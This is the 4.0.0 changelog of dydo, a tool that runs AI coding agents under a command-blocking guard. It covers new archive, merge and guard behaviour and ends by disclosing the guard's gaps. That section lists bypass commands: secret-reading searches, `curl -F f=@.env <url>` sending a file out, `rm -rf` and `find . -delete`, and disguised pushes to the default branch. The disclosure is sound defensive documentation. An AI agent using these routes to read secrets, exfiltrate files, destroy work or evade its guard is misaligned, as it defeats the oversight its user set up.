---
area: general
type: changelog
date: 2026-12-23
---

# dydo 4.0.0 - What changed, and what the guard still misses

What is different once you run 4.0.0. The steps to get there are in the
[4.0.0 upgrade notes](./dydo-4-0-0-captains-and-one-way-of-working.md#upgrade-steps).

## Installing dydo

- **No npm.** npm stays at 3.5.1. Install dydo with `dotnet tool install -g dydo`, or take the archive
  for your platform from the GitHub release, which needs no .NET. Both now carry dydo's licence and the
  notices for all third-party code in them.
- **.NET 10.0.16.** dydo now needs it, because it fixes a hole in how .NET checks certificates on Linux.
  [Check yours before you update](./dydo-4-0-0-captains-and-one-way-of-working.md#upgrade-steps).
  The archives have it built in. For later .NET fixes there, install a newer dydo.
- `eslint-plugin-dydo` is a file on the GitHub release too. `dydo/reference/stacks/typescript.md` has
  the line that installs it.

## Working with agents

- **One agent per ticket.** The agent that holds a ticket is its captain, whatever the ticket is. It
  does the work itself or splits it up. `code-writer`, `reviewer` and the other crew skills are gone.
  Their work is described in skills such as `implement` and `review`.
- **Reviews.** A review is its own Linear ticket. A problem that must be fixed now becomes a Bug under
  the ticket that was reviewed.
- **AGENTS.md** gains the section "How work happens here".
- **Specs.** A feature's spec is a Linear document on its Project, not a file in the repository.
- **Decision records.** `dydo check` looks up the principles a record cites in `applies:` and
  `weighed:`. A name it can't find is an error only when it could read your whole list of principles.
  Otherwise it is a warning.

## Commands

- **`dydo archive`** is the one command for removing branches and worktrees. `dydo archive clean` does
  what `dydo clean` did, and the old name still works. It saves uncommitted work first, now including
  files such as `.env`, and `dydo archive restore <id>` brings it back. Entries that `dydo clean` made
  stay where they are until their 90 days are over, and `restore` reads them too. New entries are kept
  for 90 days from `archive clean`, and for 30 days from `archive branch` and `archive worktree`.
  An entry goes only when its time is over.
  - **A full archive no longer drops old entries.** `archive clean` keeps up to 1 GB of uncommitted work,
    or what `clean.archiveSizeCapMb` in `dydo.json` says. It leaves a worktree alone when its work
    wouldn't fit, and says what is large and how to go on. `dydo clean` deleted the oldest entries
    instead.
  - `dydo archive list` gets longer: each squash-merged branch that `archive clean` deletes leaves an
    entry with its commits.
  - **`archive branch` and `archive worktree` delete the branch on the remote too.**
    `dydo archive restore <id> --remote` brings it back, for 30 days and from the same machine only.
  - Those two refuse a remote that isn't on github.com. There, `archive clean` still removes worktrees and
    the branches that are merged. Any other branch you delete yourself, because the guard stops agents
    from doing it.
  - Those two also need free space: 10% of the disk, and at least 5 GiB, has to stay free. Change that
    with `archive.reservePercent` and `archive.reserveBytes` in `dydo.json`.
  - `dydo archive` refuses more than `dydo clean` did, for example a worktree in the middle of a
    merge, one that was locked after the command started, or a submodule with work its remote lacks.
    It never deletes the default branch.
  - `archive clean` doesn't save a folder that Git ignores as a whole. The warning names each one as
    `NOT KEPT`. `dydo archive worktree <path>` keeps everything.
  - **On Windows, look at `dydo archive clean --dry-run <worktree>` first.** dydo's own tests of this
    command don't run there. In a OneDrive folder, or on a volume with Data Deduplication, it may delete
    uncommitted files without keeping a copy, and so may `dydo clean` in 3.6.0. We haven't tried this.
    If a line of the dry run contains `(unreadable)`, copy that file elsewhere before the real run.
- **T3 worktrees.** If you use T3 Code, dydo leaves the worktrees in T3's folder alone and says that T3
  cleans them up. T3 does that only when you turn it on, under **Settings, Worktrees, Cleanup**. T3's
  cleanup keeps a worktree with uncommitted changes. It deletes ignored files, such as `.env`, without
  a copy.
- **`dydo code-check`** runs your project's own checks, the ones `testing.runner` in `dydo.json` names.
  It is the new name of `dydo gap-check`, which keeps working in 4.0.0.
- **`dydo test`** runs your tests through DYTEST, if you have it installed (see below).
- **`dydo statechart`** no longer tries every combination of regions that always change together, which
  could use up all memory on a small model. When it draws a counterexample that repeats, it no longer
  shows a way out of the loop that the loop can't take. It also no longer refuses some correct charts.
- **`dydo token-limit`** lists the files over the size limit. With `--base <branch>` it looks only at what
  changed since that branch. `dydo check --base <branch>` warns about documents that may need a look
  after your change.
- **`dydo usage`** shows which of your Claude and Codex accounts has quota left, and when the others
  are back. It needs CLIProxyAPI running on your machine.
- **`dydo merge`** is stricter:
  - It needs `LINEAR_API_KEY`. The pull request's PASS line names a Review ticket, and that ticket must
    be Done and hold the same PASS.
  - It refuses a conflict before it writes anything, and a branch whose earlier merge was reverted
    until that work is back on it.
  - A required check that a GitHub ruleset ties to an app counts only when that app ran it.
  - It stops with an error when GitHub's answer is cut off or incomplete. Earlier versions could miss a
    failed check that way. Run the same command again. If it said that the merge may have landed, the
    second run tells you whether it did.
  - It can land a pull request on `master` or `main` without your click, if you turn that on. The pull
    request must say it is two-way, meaning a revert undoes it, and its evidence must be complete. One
    that changes a `dydo.json` always waits for you.
- **DYTEST** is a separate test program, in a private repository. If your project has a
  `dytest.profile.json` with its gate turned on, `dydo merge` asks DYTEST before it lands a change to
  the source files that profile lists, and refuses without a green result. Without a profile nothing
  changes, and a note says that DYTEST covered nothing.
- **`dydo pr-ready`** refuses a branch that adds or changes a file over 5,000 tokens, counted as bytes
  divided by 4. With `--opening` it checks a pull request whose review is still to come.
- **`dydo survey board <project>`** shows a Linear Project's open work: what has gone quiet, what runs,
  who holds it, and what waits on you. `dydo survey <project>` reads open tickets only. It
  calls a ticket `pickable` only when the ticket has the Type Feature, Bug, Review, Enablement or
  Prototype and no `nit` label.
- **`dydo map`** shows open tickets and those closed in the last 3 days. A card says what runs on its
  ticket and how its latest review ended. On a very large Project, "Show related" can take half a
  minute, and with everything expanded the map may not draw. Turn "Show related" off to get it back.
- **`dydo mode show`** says `unknown` and exits 2 when it can't read its file. It used to say `off`.
- **`dydo guard lift <minutes> [path]`** opens a protected file, such as `dydo.json`, for a limited
  time. Only you can run it, from your own terminal.
- **`dydo` written twice,** as in `dydo dydo check`, now runs nothing and exits 2. It used to run.
- **Programs come from `PATH` only.** dydo no longer starts a `git`, `gh` or check runner that merely
  lies in the current folder, or on Windows in a system folder that `PATH` doesn't name.
- **Animatics, only if your project made some with a 4.0.0 preview or its own copy of the skill.** The
  first rebuild of each one stops and lists the files in the way, because nothing recorded who made
  them. Nothing is replaced. The `/animatic` skill then builds into a new folder by itself and tells
  you where. Older voice lines may be voiced again, which costs money if your voice is a paid one.

## Work that earlier versions could lose

Earlier versions lost work in these cases, and mostly said nothing. 4.0.0 doesn't.

- **`dydo init` and a linked `CLAUDE.md`.** Where `AGENTS.md` was a link to `CLAUDE.md`,
  `dydo init claude` deleted `CLAUDE.md`, the only real file. It now keeps your text.
- **`dydo init` and a slip in a settings file.** It replaced a `.claude/settings.local.json` or
  `.codex/hooks.json` that wasn't valid JSON with its own, and your rules and hooks were gone. It now
  stops, says which file, and leaves it alone. If an agent asks for things you had already allowed or
  forbidden, look at that file: Git doesn't keep `settings.local.json`.
- **Files that aren't UTF-8.** `dydo fix` turned the accented letters of a page in an older encoding,
  such as Windows-1250, into `�` when it converted a `[[link]]` in it. `dydo init` did the same to a
  `.gitignore`. Now `dydo fix` leaves such a page as it was, names it and ends with an error: save it as
  UTF-8 and run it again. `dydo init` adds its own lines and leaves yours alone. To find old damage,
  search your files for `�`.
- **`dydo init codex` and your Codex files.** It could write its settings into the middle of a list or text
  that runs over several lines in `.codex/config.toml`, and the file could stop working. It now finds the
  right place, or stops and changes nothing. Rules you added to `.codex/rules/dydo.rules` were
  overwritten. They still leave that file, but dydo first copies it to `dydo.rules.bak` and says so.
- **The guard itself.** Where Claude's `settings.json` and `settings.local.json` are one linked file, every
  second `dydo init claude --join` took the guard out. It now stays.
- **`dydo clean` and a branch with nothing left to merge.** It deleted the branch and kept none of its
  commits, even when nothing else held them. `dydo archive clean` now saves them in the archive first.
- **`dydo clean` and a default branch you no longer fetch.** If Git was set to fetch only other branches, and
  origin's default branch was rewritten, it could take a branch for merged and lose its commits.
  `dydo archive clean` keeps every branch under such a setting, really merged ones too, and says why.
- **`dydo clean` and another repository in a worktree's old place.** If you moved a worktree by hand and put a
  separate clone where it had been, `dydo clean` could delete that clone, with commits that existed nowhere
  else. `dydo archive clean` looks again before it removes a folder, and skips one that isn't that worktree.
  Still, don't run it while something else writes into the same worktree: work saved in the last moments can
  be lost.
- **`dydo clean` and files Git ignores.** It dropped them without a word, such as a `.env` or a local
  config beside your own source. Only those under `dydo/agents/` were kept. `dydo archive clean` saves
  them all, except a folder that Git ignores as a whole, which it names.

## The guard refuses more

- `git branch -D`, `git worktree remove` and `git update-ref -d`. It points to `dydo archive`, which
  saves a copy first.
- A push to the default branch from another folder that the command names, such as
  `git -C ~/clone push` or `env -C ~/clone git push`. From a checkout on the default branch, an agent
  pushes another checkout's feature branch with `git -C <folder> push`. The bare `env -C` form stays
  refused there.
- Every `git push`, and every call that opens a pull request, when it can't start `git` at all.

An agent can now open a pull request in another repository by naming its checkout:
`env -C /full/path gh pr create --repo OWNER/REPO`.

A sub-agent, which an agent starts inside its own session, may now also run `dydo archive`, `code-check`,
`statechart`, `survey`, `test`, `token-limit` and `usage`. **So a sub-agent can delete a branch, on the
remote too:** `dydo archive branch` and `dydo archive worktree` do that once they have saved a copy.

## What happens by itself

- `dydo init <host> --join`, which the updater runs, adds a hook that runs after an agent writes a
  file. It warns about a file past the token limit and about an HTML comment in a skill file. It
  never blocks.
- `node setup-skills.mjs` links the new skills and removes the links of retired ones.
- `dydo adopt 4.0.0` records the version. Coming from before 3.6.0, it also adds the warning before an
  agent installs a package. Coming from before 3.5.0, it adds the one about documents outside `dydo/`.

## What the guard still misses

The guard stops accidents. It can't stop an agent that sets out to get around it, and it also misses
ordinary commands. Everything below gets through in 4.0.0, and did in 3.6.0. **So keep real secrets out of
folders your agents work in, commit and push often, and protect the default branch on GitHub too.**

What can happen to you:

- **A secret is printed by a search that never names its file.** `grep -rn KEY .`, `rg`, the Grep tool and
  `cat .e*` pass, and show what they find in an off-limits file. Some of these tools skip files that Git
  ignores. The guard doesn't make them.
- **Your path rules switch off.** They live in `dydo.json` and `dydo/files-off-limits.md`. After
  `git rm dydo.json`, or a switch to a branch or an old commit that has neither file, agents in that
  folder can read `.env` and change protected files. Nothing tells you. The rules return with the files.
- **A link goes around them.** After `ln -s dydo d2` an agent can change `d2/index.md`, and it can read an
  off-limits folder the same way.
- **A whole folder is deleted, protected files included.** `rm -rf ./*`, `rm -rf dydo` and `mv dydo old`
  pass. `git clean -fdx` deletes all that Git doesn't track, `.env` too. `find . -delete` takes everything,
  the `.git` folder with your history as well.
- **The default branch moves.** The guard misses a push when it can't read the folder or the branch from
  the command, as in `git -C $(pwd) push origin main`, `git push origin $BRANCH` and
  `git push origin "$(git branch --show-current)"`. It misses `git push origin HEAD:heads/main` and
  `git send-pack`, and raw `gh api` calls that move a branch or write a file on it. It also misses a
  push in another clone that stands on the default branch, while the agent's own folder doesn't:
  `(cd <clone>; git push)`, `git --git-dir=<clone>/.git push`, `GIT_DIR=<clone>/.git git push` and
  `sudo --chdir=<clone> git push`.

Other commands that change or delete a protected file, or read an off-limits one:

- **Started through another command, or by the full path:** `env rm`, `command rm`, `timeout 5 rm`,
  `nohup rm`, `xargs rm`, `/bin/rm`.
- **Tools the guard has no rule for:** `sort .env`, `base64 .env`, `curl -F f=@.env <url>`, which sends
  the file away, `curl -o <file>`, `wget -O <file>`, and editors such as `vim`. The guard knows a fixed
  list of commands. One outside it passes, even when it names the file.
- **Git itself:** `git checkout`, `git restore`, `git rm` and `git mv` on a protected file, and `git add`
  and `git show HEAD:.env` on an off-limits one.
- **Scripts and archives:** `node edit.mjs`, `python edit.py`, `tar -xf`. The guard doesn't look at what
  they do. It refuses code written into the command, as in `python -c`, but not every spelling:
  `python3.12 -c` and `node --eval` pass.
- **Some forms of common tools:** `sed -ni`, `sed --in-place=.bak`, `dd of=<file>`,
  `echo x |& tee <file>`, `rm dydo/ind*.md`, and a path with a doubled slash or `..`, as in
  `dydo//index.md` and `dydo/../dydo/index.md`.
- **A command that runs in another folder:** `rm index.md` when the agent's shell already stands in
  `dydo/`.
- **PowerShell:** `[IO.File]::WriteAllText(...)`, `iex '...'`, `Rename-Item`, and paths in curly quotes.
- **Backslashes:** in PowerShell, a path with backslashes that is unquoted or in double quotes, such as
  `Remove-Item dydo\files-off-limits.md`. In Git Bash on Windows, one in double quotes. Forward slashes
  and single quotes are recognised.
- **Full paths in Git Bash on Windows:** `rm /c/Users/me/project/dydo/index.md`. A rule that names a path
  from the project's root misses that spelling. A rule for a file name, such as `.env`, still holds.

And if the guard hits an error it didn't expect, it prints a warning and lets the call through.

## Mutation testing

Mutation testing puts small faults into your code and sees whether a test notices. DYTEST 0.2.0 can do it.
You start it by hand, and no gate asks for it. Know two things before you do:

- It ends with exit 1 even when your tests caught every fault. Read the result, not the exit code.
- It runs the faulty code as you, with access to your files and your desktop. One run opened a text
  editor. Run it only behind a shield. dydo's repository has one for its own code,
  `DynaDocs.Tests/mutation/run.sh`. Behind it the faulty code can't open anything on your desktop or
  change your files, but it can still read them. `dydo/guides/testing-mutation.md` explains it.

## Files Changed

- **Commands:** `Commands/` and `Services/`, above all archive, merge, survey, map, usage, the guard and
  the document checks; `Models/`, `Rules/` and `viewer/`.
- **Skills and templates:** `skills/`, `setup-skills.mjs`, `Scaffold/` and `third-party-notices/`.
- **Lint packages:** `lint/Dydo.Analyzers` and `lint/eslint-plugin-dydo`, both new.
- **Checks and release:** `.github/`, `DynaDocs.Tests/` and `tools/`.
- **Documents:** `dydo/guides/`, `dydo/reference/`, `dydo/understand/`, `dydo/project/decisions/`,
  `README.md`, and the changelog pages from 2026-11-10 on, most of which list their own files.

## Related

- [4.0.0 upgrade notes](./dydo-4-0-0-captains-and-one-way-of-working.md)
- [One archive command](./dyd-1261-one-archive-command.md)
- [Changelog](../../_changelog.md)
